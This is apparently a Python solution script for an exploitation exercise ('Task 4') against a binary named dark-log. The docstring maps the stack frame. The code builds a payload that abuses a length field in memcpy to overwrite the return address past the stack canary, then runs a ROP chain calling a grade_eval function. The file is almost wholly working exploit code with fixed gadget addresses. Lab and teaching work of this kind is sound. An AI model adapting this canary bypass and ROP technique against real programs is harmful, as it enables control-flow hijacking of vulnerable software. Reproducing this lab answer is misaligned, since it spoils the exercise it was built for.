#!/usr/bin/env python3
"""Task 4: bypass the canary in dark-log via memcpy(f.logMsg + f.len, ...).

input() lays the frame out as:
    expression  at $rbp-0x120
    logMsg      at $rbp-0x0a0
    len         at $rbp-0x020
    canary      at $rbp-0x008
    return addr at $rbp+0x008

memcpy(f.logMsg + f.len, f.expression, 128) becomes a write-what-where:
with len = 0xA8 the destination is (rbp-0xa0) + 0xa8 = rbp+8, i.e. exactly
the return address, while the canary is never touched.
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

chain  = p64(0x4018A4)   # ret (stack alignment)
chain += p64(0x4018A3)   # pop rdi; ret
chain += p64(4)
chain += p64(0x401677)   # grade_eval
chain += p64(0)

LEN = 0x0A8              # (rbp-0xa0) + 0xa8 = rbp+8

payload  = chain + b"A" * (0x100 - len(chain))
payload += struct.pack("<I", LEN)
payload += b"\n"

sys.stdout.buffer.write(payload)
